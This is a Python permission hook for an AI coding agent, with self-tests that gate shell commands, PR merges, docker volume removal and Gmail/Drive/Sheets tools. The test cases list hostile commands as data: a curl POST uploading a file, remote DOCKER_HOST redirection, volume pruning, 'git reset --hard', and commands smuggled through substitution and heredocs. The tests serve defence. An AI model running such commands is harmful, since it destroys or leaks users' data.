        cases = [(cmd, ctx, ctx.get("cwd") if isinstance(ctx, dict) else main, want) for cmd, ctx, want in cases]
        cases += [(ok, {"cwd": cwd}, start, want) for cwd, start, want in (
            (sub, main, "allow"), (main, link, "allow"), (link, main, "allow"),
            (main, wt, "deny"),                               # a worktree thread that moved into the main checkout
            (clone, main, "deny"), (main, clone, "deny"),     # a clone, moved into or out of
            (main, other, "deny"), (main, sub, "deny"), (main, root, "deny"), (main, plain, "deny"),
            (main, None, "deny"), (main, "", "deny"), (main, ".", "deny"), (main, os.path.join(root, "missing"), "deny"))]
        for cmd, ctx, start, want in cases:
            n += 1
            started_in(start)
            got, why = decide(cmd, ctx)
            calls = asked()
            if got != want or calls != (once if want == "allow" else []):
                bad += 1
                print(f"FAIL want {want} got {got} ({why}), asked {calls}: {cmd!r} ctx={ctx} start={start}")
        started_in(main)
        # the refusal of the old form gives the new one
        n += 1
        why = decide("gh pr merge 12 --merge", {"cwd": main})[1]
        if "gh pr merge <n> --merge --match-head-commit <commit>" not in why:
            bad += 1
            print(f"FAIL the old form's refusal does not give the new form: {why}")
        # only the merge check's exact yes allows
        for code, want, shown in ANSWERS:
            n += 1
            answer(code)
            MERGE_SECONDS, began = 6 if "sleep" in code else 50, time.monotonic()    # git calls count too
            got, why = decide(ok, {"cwd": main})
            calls = asked()
            if got != want or shown not in why or calls != once or time.monotonic() - began > 30:
                bad += 1
                print(f"FAIL want {want} ({shown}) got {got} ({why}), asked {calls}: merge check {code!r}")
        # no merge check, or no time left to ask it
        answer(f"print({YES!r})")
        fake = MERGE_CHECK
        for MERGE_CHECK, MERGE_SECONDS in ((os.path.join(root, "gone.py"), 50), (root, 50), (fake, 0)):
            n += 1
            got, why = decide(ok, {"cwd": main})
            if got != "deny" or asked():
                bad += 1
                print(f"FAIL want deny got {got} ({why}): merge check {MERGE_CHECK} in {MERGE_SECONDS} s")
        MERGE_CHECK, MERGE_SECONDS = fake, 50
        # the hook entry point: a full input from the batch-mode checkout allows; the same from a worktree
        # or a subagent denies
        for ctx, want in [({"cwd": main}, "allow"), ({"cwd": wt}, "deny"),
                          ({"cwd": main, "permission_mode": "auto"}, "allow"),
                          ({"cwd": main, "tool_name": "Monitor"}, "deny"),
                          ({"cwd": main, "agent_id": "a1", "agent_type": "general-purpose"}, "deny")]:
            n += 1
            got = handle(json.dumps({"tool_name": "Bash", "tool_input": {"command": ok}, **ctx}))
            calls = asked()
            if (got and got[0]) != want or calls != (once if want == "allow" else []):
                bad += 1
                print(f"FAIL want {want} got {got}, asked {calls}: handle ctx={ctx}")
        started_in(saved[2])
        os.chdir(here)
    MERGE_CHECK, MERGE_SECONDS = saved[:2]
    return n, bad


def stack_tests():
    """Removing a worktree's own stack: (command, cwd, want), against throwaway worktrees."""
    import os, tempfile
    global T3_WORKTREES
    bad = n = 0
    saved = T3_WORKTREES
    with tempfile.TemporaryDirectory() as root:
        root = os.path.realpath(root)
        T3_WORKTREES = os.path.join(root, "t3")
        me = "feat-x-0123456789abcdef"

        def put(base, rel, text):
            path = os.path.join(base, rel)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w") as f:
                f.write(text)

        plain = "services:\n  db:\n    image: x\n    volumes: [db:/d]\nvolumes:\n  db:\n"
        main = _repo(root, "proj", "# P\n")
        trees = {}
        for key, folder in [("own", me), ("fixed", "feat-f-0123456789abcdef"), ("env", "feat-e-0123456789abcdef"),
                            ("inc", "feat-i-0123456789abcdef"), ("short", "proj-b")]:
            trees[key] = os.path.join(T3_WORKTREES, "proj", folder)
            _git(main, "worktree", "add", "-q", "-b", "b-" + key, trees[key])
            put(trees[key], "infra/compose.yaml", plain)
            put(trees[key], "compose.yaml", plain)
        put(trees["fixed"], "compose.yaml", plain + "    name: shared_db\n")
        put(trees["own"], "infra/fixed.yaml", plain + "    name: shared_db\n")
        put(trees["own"], "infra/flow.yaml", "services: {}\nvolumes: {db: {name: shared_db}}\n")
        put(trees["own"], "infra/quoted.yaml", 'services: {}\n"volumes":\n  db: {"name": "shared_db"}\n')
        put(trees["own"], "infra/anchor.yaml", "x-v: &v\n  name: shared_db\nservices: {}\nvolumes:\n  db: *v\n")
        put(trees["env"], ".env", "A=1\nCOMPOSE_FILE=/elsewhere/compose.yaml\n")
        put(trees["inc"], "compose.yaml", "include:\n  - /elsewhere/compose.yaml\n" + plain)
        put(root, "outside.yaml", plain)
        os.symlink(os.path.join(root, "outside.yaml"), os.path.join(trees["own"], "link.yaml"))
        hand = os.path.join(root, me)                                    # a hand-made worktree, same name
        _git(main, "worktree", "add", "-q", "-b", "b-hand", hand)
        clone = os.path.join(T3_WORKTREES, "proj", "feat-c-0123456789abcdef")    # a clone, not a worktree
        _git(root, "clone", "-q", main, clone)
        own = trees["own"]
        down = f"docker compose -p {me} down -v"
        cases = [
            (down, own, "allow"),
            (down, os.path.join(own, "infra"), "allow"),
            (f"docker compose --project-name={me} -f infra/compose.yaml down --volumes --remove-orphans", own, "allow"),
            (f'docker compose -p "{me}" -f infra/compose.yaml down -v', own, "allow"),
            (f"cd infra && docker compose -p {me} -f compose.yaml down -v 2>&1 | tail -3", own, "allow"),
            (f"docker compose -p {me} \\\n  down -v", own, "allow"),
            (f"docker compose -p {me} down -v >/dev/null 2>&1; docker ps", own, "allow"),
            (f"docker volume rm {me}_db", own, "allow"),
            (f"docker volume rm -f {me}_db {me}_cache", own, "allow"),
            ("docker compose -p aconta-p1 down", own, "allow"),            # no volumes: as before
            # no name: refused with a hint, only where the hint can work
            ("docker compose down -v", own, "deny"),
            ("cd infra && docker compose -f compose.yaml down --volumes", own, "deny"),
            ("docker compose down -v", hand, "ask"),
            ("docker compose down -v", main, "ask"),
            (f"cd {main} && docker compose down -v", own, "ask"),
            ("docker compose $ARGS down -v", own, "ask"),
            # not provably its own
            (down, main, "ask"),
            (down, hand, "ask"),
            (down, clone, "ask"),
            (down, root, "ask"),
            (down, None, "ask"),
            (f"cd {own} && {down}", main, "ask"),
            ("docker compose -p proj-b down -v", trees["short"], "ask"),
            ("docker compose -p proj down -v", own, "ask"),
            (f"docker compose -p {me}x down -v", own, "ask"),
            (f"docker compose -p {me} -p proj down -v", own, "ask"),
            (f"P={me}; docker compose -p $P down -v", own, "ask"),
            (f"docker compose -p $(echo {me}) down -v", own, "ask"),
            (f"docker compose -p `echo {me}` down -v", own, "ask"),
            (f"docker compose -p {me}\u00a0down -v", own, "ask"),
            ("docker compose -p feat-x-\u0660123456789abcdef down -v", own, "ask"),
            (f"docker -H ssh://h compose -p {me} down -v", own, "ask"),
            (f"docker --context prod compose -p {me} down -v", own, "ask"),
            (f"DOCKER_HOST=ssh://h {down}", own, "ask"),
            (f"export DOCKER_HOST=ssh://h; {down}", own, "ask"),
            (f"docker context use prod; {down}", own, "ask"),
            (f". ./x.sh; {down}", own, "ask"),
            (f"COMPOSE_FILE=/x/compose.yaml {down}", own, "ask"),
            (f"docker compose -p {me} -f {root}/outside.yaml down -v", own, "ask"),
            (f"docker compose -p {me} -f link.yaml down -v", own, "ask"),
            (f"docker compose -p {me} -f missing.yaml down -v", own, "ask"),
            (f"cd /tmp && {down}", own, "ask"),
            (f"cd $X && {down}", own, "ask"),
            (f"cd .. && {down}", own, "ask"),
            (f"pushd /tmp; {down}", own, "ask"),
            (f"docker compose -p {me} -f infra/fixed.yaml down -v", own, "ask"),
            (f"docker compose -p {me} -f infra/flow.yaml down -v", own, "ask"),
            (f"docker compose -p {me} -f infra/quoted.yaml down -v", own, "ask"),
            (f"docker compose -p {me} -f infra/anchor.yaml down -v", own, "ask"),
            (f"docker compose -p {me} --project-directory /x down -v", own, "ask"),
            ("docker compose -p feat-f-0123456789abcdef down -v", trees["fixed"], "ask"),
            ("docker compose -p feat-e-0123456789abcdef down -v", trees["env"], "ask"),
            ("docker compose -p feat-i-0123456789abcdef down -v", trees["inc"], "ask"),
            (f"docker compose -p {me} down --rmi all -v", own, "ask"),
            (f"docker volume rm {me}", own, "ask"),
            (f"docker volume rm {me}_db proj_db", own, "ask"),
            (f"docker volume rm {me}_db $V", own, "ask"),
            (f"docker volume rm {me}_db `docker volume ls -q`", own, "ask"),
            (f"docker volume rm {me}_db `cat vols.txt`", own, "ask"),
            (f"docker volume rm {me}_db $(cat vols.txt)", own, "ask"),
            (f"docker volume rm {me}_db <(cat vols.txt)", own, "ask"),
            (f"docker volume rm {me}_db \\\n proj_db", own, "ask"),
            (f"docker volume rm {me}_db\u00a0proj_db", own, "ask"),
            (f"docker volume rm {me}_db 'proj_db'", own, "ask"),
            (f"docker compose -p {me} `echo -p proj` down -v", own, "ask"),
            # what follows a heredoc marker, a comment or an escaped backslash is still a command
            (f"docker volume rm {me}_db && cat <<EOF > n.txt && docker compose -p proj down -v\nx\nEOF", own, "ask"),
            (f"docker volume rm {me}_db; cat <<EOF > n.txt; docker volume rm proj_db\nx\nEOF", own, "ask"),
            (f"docker volume rm {me}_db; cat <<EOF > n.txt\nx\nEOF", own, "allow"),
            (f"docker volume rm {me}_db # old \\\ndocker volume rm proj_db", own, "ask"),
            (f"docker volume rm {me}_db; echo x \\\\\ndocker volume rm proj_db", own, "ask"),
            (f"docker volume rm {me}_db; echo 'x \\\n'; docker volume rm proj_db", own, "ask"),
            (f"docker volume rm {me}_db & docker volume rm proj_db", own, "ask"),
            (f"docker volume rm {me}_db # done", own, "allow"),
            (f"DOCKER_\\\nHOST=ssh://h; {down}", own, "ask"),
            (f"docker volume rm {me}_{{db,x}} proj_db", own, "ask"),
            (f"docker volume rm {me}_db; docker volume rm proj_db", own, "ask"),
            (f"{down}; docker compose -p proj down -v", own, "ask"),
            (f"{down}\ndocker volume prune -f", own, "ask"),
            (f"{down} && git reset --hard", own, "ask"),
            (f"bash -c '{down}'", own, "ask"),
            (f"bash <<EOF\n{down}\nEOF", own, "ask"),
            (f"echo '{down}' | bash; docker volume rm proj_db", own, "ask"),
        ]
        for cmd, cwd, want in cases:
            n += 1
            got, why = decide(cmd, {"cwd": cwd} if cwd else None)
            if got != want:
                bad += 1
                print(f"FAIL want {want} got {got} ({why}): {cmd!r} cwd={cwd}")
    T3_WORKTREES = saved
    return n, bad


GM, GC, GD, GS = ("mcp__claude_ai_" + s + "__" for s in ("Gmail", "Google_Calendar", "Google_Drive", "Google_Sheets"))
CD, CA = "mcp__claude_ai_Claude_Docs__", "mcp__claude-artifacts__"
# every tool known on 2026-12-27 with an empty input, plus one that does not exist yet per server
TOOL_TESTS = [(p + t, {}, want) for p, want, names in [
    (GM, "allow", "search_threads get_message get_thread get_draft list_drafts list_labels download_gmail_attachment "
                  "create_draft update_draft create_label update_label label_message label_thread unlabel_message "
                  "unlabel_thread update_message_labels unmark_message_spam unmark_thread_spam untrash_message "
                  "untrash_thread"),
    (GM, "ask", "send_message reply forward trash_message trash_thread delete_draft delete_label mark_message_spam "
                "mark_thread_spam apply_sensitive_message_label apply_sensitive_thread_label brand_new_tool"),
    (GC, "allow", "get_event list_calendars list_events search_events suggest_time"),
    (GC, "ask", "create_event update_event delete_event respond_to_event brand_new_tool"),
    (GD, "allow", "download_file_content get_file_metadata get_file_permissions get_shared_drive_metadata "
                  "list_file_revisions list_recent_files list_shared_drives read_file_content search_files create_file"),
    (GD, "ask", "share_file trash_file request_access update_file copy_file brand_new_tool"),
    (GS, "allow", "get_spreadsheet get_values append_values insert_dimension update_formulas update_values"),
    (GS, "ask", "batch_clear_values copy_sheet_to_another_spreadsheet update_spreadsheet brand_new_tool"),
    (CD, "allow", "guide query read export update"),
    (CD, "ask", "delete create batch brand_new_tool"),
    (CA, "allow", "guide get_artifact read_artifact read_shared_artifact read_file read_asset read_comments "
                  "read_all_comments read_declaration list_artifacts list_assets list_files list_types describe_type "
                  "describe_capabilities db_get db_list db_query db_profiles db_rules_get db_usage db_whoami "
                  "publish_version publish_files edit_version create_from_type copy_file copy_asset upload_asset "
                  "db_str_replace pin_artifact unpin_artifact watch unwatch"),
    (CA, "ask", "delete_artifact delete_asset reply_comment reply_shared_comment resolve_comment declare_capabilities "
                "db_write db_write_files brand_new_tool"),
    ("mcp__claude_ai_New_Server__", "ask", "read anything"),
] for t in names.split()]
TOOL_TESTS += [
    # free tools whose input shares or deletes
    (GM + "label_message", {"messageId": "1", "labelIds": ["STARRED"]}, "allow"),
    (GM + "label_message", {"messageId": "1", "labelIds": ["TRASH"]}, "ask"),
    (GM + "label_message", {"messageId": "1", "labelIds": "[\"TRASH\"]"}, "ask"),      # a list sent as text
    (GM + "label_thread", {"threadId": "1", "labelIds": ["INBOX", "spam"]}, "ask"),
    (GM + "update_message_labels", {"messageId": "1", "addLabelIds": ["TRASH"]}, "ask"),
    (GD + "create_file", {"title": "x", "textContent": "y"}, "allow"),
    (GD + "create_file", {"title": "x", "parentId": "abc"}, "ask"),
    (GS + "update_spreadsheet", {"requests": [{"updateCells": {}}, {"addSheet": {}}]}, "allow"),
    (GS + "update_spreadsheet", {"requests": [{"updateCells": {}}, {"deleteSheet": {"sheetId": 1}}]}, "ask"),
    (GS + "update_spreadsheet", {"requests": [{"addProtectedRange": {}}]}, "ask"),
    (GS + "update_spreadsheet", {"requests": "[{\"deleteSheet\": {}}]"}, "ask"),
    (CD + "create", {"object": "file", "payload": {}}, "allow"),
    (CD + "create", {"object": "utterance", "payload": {}}, "ask"),
    (CD + "update", {"ref": {"object": "node", "id": "1"}, "payload": {"ops": [{"op": "delete"}]}}, "allow"),
    (CD + "update", {"ref": {"object": "utterance", "id": "1"}, "payload": {}}, "ask"),
    (CD + "batch", {"batch": [], "container": {"kind": "project", "create": {}}}, "allow"),
    (CD + "batch", {"batch": [{"verb": "create", "object": "file"}, {"verb": "update", "ref": {"object": "node"}}]},
     "allow"),
    (CD + "batch", {"batch": [{"verb": "update", "ref": {"object": "node"}}, {"verb": "delete"}]}, "ask"),
    (CD + "batch", {"batch": [{"verb": "create", "object": "utterance"}]}, "ask"),
    (CD + "batch", {"batch": [{"object": "file"}]}, "ask"),
    (CA + "publish_version", {"content": "x", "slug": "s", "base_version": "1"}, "allow"),
    (CA + "publish_version", {"content": "x", "slug": "s", "shared_live": "org"}, "ask"),
    (CA + "edit_version", {"slug": "s", "shared_live": "public"}, "ask"),
    (CA + "publish_files", {"files": [], "slug": "s", "remove": ["a.css"]}, "ask"),
    (CA + "publish_files", {"files": [{"as": "index.html"}], "slug": "s", "mode": "replace"}, "ask"),
    (CA + "db_write", {"slug": "s", "ops": [{"op": "set", "path": "a/b", "data": {}}]}, "allow"),
    (CA + "db_write", {"slug": "s", "ops": "[{\"op\": \"delete\"}]"}, "ask"),
    (CA + "db_write_files", {"slug": "s", "files": [{"op": "set", "path": "a/b", "file_path": "/x"}]}, "allow"),
    (CA + "db_write_files", {"slug": "s", "files": [{"op": "delete", "path": "a/b"}]}, "ask"),
    (CD + "batch", {"batch": "[{\"verb\": \"delete\"}]"}, "ask"),
    (CA + "db_write", {"slug": "s", "ops": [{"op": "set", "path": "a/b"}, {"op": "delete", "path": "a/c"}]}, "ask"),
    # the built-in Artifact tools
    ("Artifact", {"file_path": "/x/a.html", "description": "d", "icon": "map"}, "allow"),
    ("Artifact", {"action": "publish", "file_path": "/x/a.html"}, "allow"),
    ("Artifact", {"action": "publish", "file_path": "/x/a.html", "url": "https://claude.ai/x"}, "ask"),
    ("Artifact", {"action": "publish", "file_path": "/x/a.html", "shared_live": "org"}, "ask"),
    ("Artifact", {"action": "quickstart", "intent": "x"}, "allow"),
    ("Artifact", {"action": "delete", "url": "https://claude.ai/x"}, "ask"),
    ("Artifact", {"action": "share"}, "ask"),
    ("Artifact", {}, "ask"),
    ("ArtifactCheck", {}, "allow"),
    ("ArtifactComments", {"action": "reply"}, "ask"),
    ("ArtifactData", {"action": "delete"}, "ask"),
]


def mode_tests():
    """The hook entry point for each tool and permission mode: (tool, input, mode, want)."""
    bad = n = 0

    def sh(command):
        return {"command": command}

    cases = [("Monitor", sh("tail -f a.log | grep x"), "acceptEdits", "allow"),
             ("Monitor", sh("sudo tail -f /x"), "acceptEdits", "ask"),
             ("Monitor", sh("curl -X POST https://example.com -d @f"), "bypassPermissions", "deny"),
             ("Monitor", sh("gh pr merge 3 --merge"), "bypassPermissions", "deny"),
             ("Monitor", {"ws": {"url": "wss://x"}}, "default", None),
             # auto mode: an allow would skip the classifier, so the hook stays silent
             ("Bash", sh("ls"), "auto", None), ("Monitor", sh("ls"), "auto", None),
             ("Bash", sh("sudo ls"), "auto", "ask"), ("Bash", sh("docker push x"), "auto", "deny"),
             ("Bash", sh("gh pr merge 3 --merge"), "auto", "deny"),
             (GM + "create_draft", {}, "auto", None), (GM + "send_message", {}, "auto", "ask"),
             ("Bash", sh("ls"), "plan", "allow"), ("Monitor", sh("ls"), "plan", None),
             (GS + "update_values", {}, "plan", None), (GM + "send_message", {}, "plan", "ask"),
             ("Read", {}, "default", None), ("BashOutput", {}, "default", None), ("Skill", {}, "default", None),
             ("mcp__t3-code__t3_thread_send", {}, "bypassPermissions", None),
             # input the hook cannot read asks
             ("Bash", sh(12), "default", "ask"), ("Bash", "x", "default", "ask"), ("Bash", {}, "default", "ask"),
             ("Monitor", None, "default", "ask"), (GM + "create_draft", "x", "default", "ask"),
             (GM + "send_message", None, "auto", "ask")]
    cases += [(t, i, "bypassPermissions", w) for t, i, w in TOOL_TESTS]
    for tool, tool_input, mode, want in cases:
        n += 1
        got = handle(json.dumps({"tool_name": tool, "tool_input": tool_input, "permission_mode": mode}))
        if (got and got[0]) != want:
            bad += 1
            print(f"FAIL want {want} got {got}: {tool} {tool_input} mode={mode}")
    return n, bad


def self_test():
    global MERGE_CHECK
    MERGE_CHECK = "/nonexistent/merge-check.py"           # no test ever asks the installed one
    bad = 0
    for cmd, want in TESTS:
        got, why = decide(cmd)
        if got != want:
            bad += 1
            print(f"FAIL want {want} got {got} ({why}): {cmd!r}")
    for raw, want in HANDLE_TESTS:
        got = handle(raw)
        if (got and got[0]) != want:
            bad += 1
            print(f"FAIL want {want} got {got}: handle({raw!r})")
    total = len(TESTS) + len(HANDLE_TESTS)
    for group in (batch_tests, stack_tests, mode_tests):
        n, failed = group()
        total, bad = total + n, bad + failed
    print(f"{total - bad}/{total} passed")
    return bad


def out(decision, reason):
    print(json.dumps({"hookSpecificOutput": {
        "hookEventName": "PreToolUse",
        "permissionDecision": decision,
        "permissionDecisionReason": reason}}))
    sys.exit(0)


def handle(raw):
    """Decide on one hook input. None leaves the call to Claude Code's normal flow."""
    try:
        data = json.loads(raw)
        tool, args = data["tool_name"], data.get("tool_input")
        coordinator_merge = False
        if tool in ("Bash", "Monitor"):
            if tool == "Monitor" and "command" not in args and "ws" in args:
                return None                               # a WebSocket watch runs no command
            result = decide(args["command"], data)
            coordinator_merge = result[0] == "allow" and merge_mentioned(args["command"])
        elif CONNECTED.match(tool):
            result = connected(tool, args)
        else:
            return None
        # In auto mode an allow would skip the classifier, so stay silent and let it judge the call. In plan mode
        # an allow could let a tool other than Bash write while a plan is still being made.
        mode = data.get("permission_mode")
        if result[0] == "allow" and not coordinator_merge and (mode == "auto" or mode == "plan" and tool != "Bash"):
            return None
        return result
    except Exception as err:
        if merge_mentioned(raw if isinstance(raw, str) else ""):
            return "deny", f"Blocked by policy: {MERGE_WHY}: hook input could not be read"
        return "ask", f"Policy check: the policy hook failed on this call ({type(err).__name__})"


if __name__ == "__main__":
    if sys.argv[1:] == ["--test"]:
        sys.exit(1 if self_test() else 0)
    try:
        result = handle(sys.stdin.read())
    except Exception:
        result = "ask", "Policy check: the policy hook failed on this call"
    if result is None:
        sys.exit(0)
    out(*result)
